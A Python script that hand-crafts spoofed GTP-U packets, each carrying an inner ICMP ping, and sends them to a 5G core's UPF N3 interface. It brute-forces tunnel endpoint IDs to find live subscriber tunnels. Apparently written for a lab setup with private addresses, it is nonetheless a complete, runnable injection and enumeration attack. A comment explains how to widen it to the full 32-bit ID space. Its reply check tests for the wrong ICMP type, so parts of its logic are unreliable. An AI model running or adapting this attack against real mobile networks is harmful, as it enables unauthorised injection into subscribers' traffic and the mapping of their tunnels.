import socket
import struct
import select

# Define the IP and UDP headers
IP_HEADER = struct.Struct("!BBHHHBBH4s4s")
UDP_HEADER = struct.Struct("!HHHH")

# Define the GTP-U header
GTPU_HEADER = struct.Struct("!BBHL")

# Define the ICMP header
ICMP_HEADER = struct.Struct("!BBHHH")

# Define the IP and UDP checksum functions
def ip_checksum(data):
    s = 0
    for i in range(0, len(data), 2):
        w = (data[i] << 8) + data[i+1]
        s = s + w
    s = (s >> 16) + (s & 0xffff)
    s = ~s & 0xffff
    return s

def udp_checksum(data, src_ip, dst_ip):
    src_addr = socket.inet_aton(src_ip)
    dst_addr = socket.inet_aton(dst_ip)
    proto = socket.IPPROTO_UDP
    udp_len = len(data)
    pad = b'\x00' if udp_len % 2 == 1 else b''
    pseudo_header = src_addr + dst_addr + struct.pack('!BBH', 0, proto, udp_len)
    checksum_data = pseudo_header + data + pad
    return ip_checksum(checksum_data)

# Define the inner and outer IP addresses
inner_dst_ip = "192.168.56.130" # UE IP
inner_src_ip = "10.45.0.4" # your internet IP
outer_dst_ip = "192.168.56.120" # UPF N3 IP
outer_src_ip = "192.168.56.130" # your internet IP

# Define the UDP ports
udp_src_port = 2152 # GTP-U port
udp_dst_port = 2152 # GTP-U port

# Define the GTP-U parameters
gtpu_version = 1 # GTP version 1
gtpu_flags = 0x30 # Protocol type and extension header flag bits set to 1
gtpu_type = 255 # G-PDU
gtpu_length = 0 # To be calculated later
gtpu_teid = 0 # To be brute forced later

# Define the ICMP parameters
icmp_type = 8 # Echo request
icmp_code = 0 # No code
icmp_checksum = 0 # To be calculated later
icmp_id = 1234 # Arbitrary identifier
icmp_seq = 1 # Sequence number

# Create a raw socket for sending packets
raw_sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)

# Create an ICMP socket for receiving replies
icmp_sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)

# Bind the ICMP socket to the inner source IP address
icmp_sock.bind((outer_src_ip, 0))

# Loop through all possible TEID values from 0 to 2^32 - 1. Salim. Change the range as you please.
#for teid in range(0, (1 << 32)):
for teid in range(5, 20):
    # Build the ICMP header with the current sequence number and checksum
    icmp_header_data = ICMP_HEADER.pack(icmp_type, icmp_code, icmp_checksum, icmp_id, icmp_seq)
    icmp_checksum_data = ip_checksum(icmp_header_data)
    icmp_header_data = ICMP_HEADER.pack(icmp_type, icmp_code, icmp_checksum_data, icmp_id, icmp_seq)

    # Build the inner IP header with the current checksum
    inner_ip_ver_ihl = (4 << 4) + (IP_HEADER.size >> 2) # Version and header length
    inner_ip_tos = 0 # Type of service
    inner_ip_tot_len = IP_HEADER.size + ICMP_HEADER.size # Total length
    inner_ip_id = teid & 0xffff # Identification (use lower bits of TEID)
    inner_ip_frag_off = 0 # Fragment offset
    inner_ip_ttl = 64 # Time to live
    inner_ip_proto = socket.IPPROTO_ICMP # Protocol
    inner_ip_check = 0 # Checksum (to be calculated later)
    inner_ip_saddr = socket.inet_aton(inner_src_ip) # Source address
    inner_ip_daddr = socket.inet_aton(inner_dst_ip) # Destination address

    inner_ip_header_data = IP_HEADER.pack(inner_ip_ver_ihl, inner_ip_tos, inner_ip_tot_len,
                                          inner_ip_id, inner_ip_frag_off, inner_ip_ttl,
                                          inner_ip_proto, inner_ip_check,
                                          inner_ip_saddr, inner_ip_daddr)

    inner_ip_checksum_data = ip_checksum(inner_ip_header_data)
    inner_ip_header_data = IP_HEADER.pack(inner_ip_ver_ihl, inner_ip_tos, inner_ip_tot_len,
                                          inner_ip_id, inner_ip_frag_off, inner_ip_ttl,
                                          inner_ip_proto, inner_ip_checksum_data,
                                          inner_ip_saddr, inner_ip_daddr)

    # Build the GTP-U header with the current TEID and length
    gtpu_length_data = GTPU_HEADER.size + inner_ip_tot_len # Length of GTP-U header and inner IP packet
    gtpu_version_flags = (gtpu_version << 5) | gtpu_flags
    gtpu_header_data = GTPU_HEADER.pack(gtpu_version_flags, gtpu_type, gtpu_length_data, teid)

    # Build the outer IP header with the current checksum
    outer_ip_ver_ihl = (4 << 4) + (IP_HEADER.size >> 2) # Version and header length
    outer_ip_tos = 0 # Type of service
    outer_ip_tot_len = IP_HEADER.size + UDP_HEADER.size + gtpu_length_data # Total length
    outer_ip_id = 0 # Identification
    outer_ip_frag_off = 0 # Fragment offset
    outer_ip_ttl = 64 # Time to live
    outer_ip_proto = socket.IPPROTO_UDP # Protocol
    outer_ip_check = 0 # Checksum (to be calculated later)
    outer_ip_saddr = socket.inet_aton(outer_src_ip) # Source address
    outer_ip_daddr = socket.inet_aton(outer_dst_ip) # Destination address

    outer_ip_header_data = IP_HEADER.pack(outer_ip_ver_ihl, outer_ip_tos, outer_ip_tot_len,
                                          outer_ip_id, outer_ip_frag_off, outer_ip_ttl,
                                          outer_ip_proto, outer_ip_check,
                                          outer_ip_saddr, outer_ip_daddr)

    outer_ip_checksum_data = ip_checksum(outer_ip_header_data)
    outer_ip_header_data = IP_HEADER.pack(outer_ip_ver_ihl, outer_ip_tos, outer_ip_tot_len,
                                          outer_ip_id, outer_ip_frag_off, outer_ip_ttl,
                                          outer_ip_proto, outer_ip_checksum_data,
                                          outer_ip_saddr, outer_ip_daddr)

    # Build the UDP header with the current checksum
    udp_len = UDP_HEADER.size + gtpu_length_data # Length of UDP header and GTP-U header and inner IP packet
    udp_check = 0 # Checksum (to be calculated later)

    udp_header_data = UDP_HEADER.pack(udp_src_port, udp_dst_port, udp_len, udp_check)
    udp_checksum_data = udp_checksum(udp_header_data + gtpu_header_data + inner_ip_header_data + icmp_header_data,
                                          outer_src_ip, outer_dst_ip)
    udp_header_data = UDP_HEADER.pack(udp_src_port, udp_dst_port, udp_len, udp_checksum_data)

    # Build the final packet by concatenating all the headers and data
    packet = outer_ip_header_data + udp_header_data + gtpu_header_data + inner_ip_header_data + icmp_header_data

    # Send the packet to the destination address using the raw socket
    raw_sock.sendto(packet, (outer_dst_ip, 0))

    # Wait for a reply from either the raw socket or the ICMP socket with a timeout of 1 second
    ready_socks, _, _ = select.select([raw_sock, icmp_sock], [], [], 1)

    # If the ICMP socket is ready to receive data
    if icmp_sock in ready_socks:
        # Receive up to 4096 bytes of data from the ICMP socket
        data, addr = icmp_sock.recvfrom(4096)

        # Parse the IP header from the data
        ip_ver_ihl, ip_tos, ip_tot_len, ip_id, ip_frag_off,\
        ip_ttl, ip_proto, ip_check,\
        ip_saddr_bytes, ip_daddr_bytes = IP_HEADER.unpack(data[:IP_HEADER.size])

        # Extract the source and destination IP addresses from the bytes
        ip_saddr = socket.inet_ntoa(ip_saddr_bytes)
        ip_daddr = socket.inet_ntoa(ip_daddr_bytes)

        # Check if the IP protocol is ICMP and the destination IP address matches the inner source IP address
        if ip_proto == socket.IPPROTO_ICMP and ip_daddr == inner_src_ip:
            # Parse the ICMP header from the data
            icmp_type_rpl, icmp_code_rpl,\
            icmp_checksum_rpl,\
            icmp_id_rpl,\
            icmp_seq_rpl = ICMP_HEADER.unpack(data[IP_HEADER.size:IP_HEADER.size+ICMP_HEADER.size])

            # Check if the ICMP type is echo reply and the identifier and sequence number match the request we sent
            if icmp_type_rpl == 8 and icmp_id_rpl == icmp_id and icmp_seq_rpl == icmp_seq:
                # Print the reply information
                print(f"Received ICMP reply from {ip_saddr} for TEID {teid}")
                break

        # Increment the sequence number for the next ICMP request
        icmp_seq += 1

# Close the sockets
raw_sock.close()
icmp_sock.close()

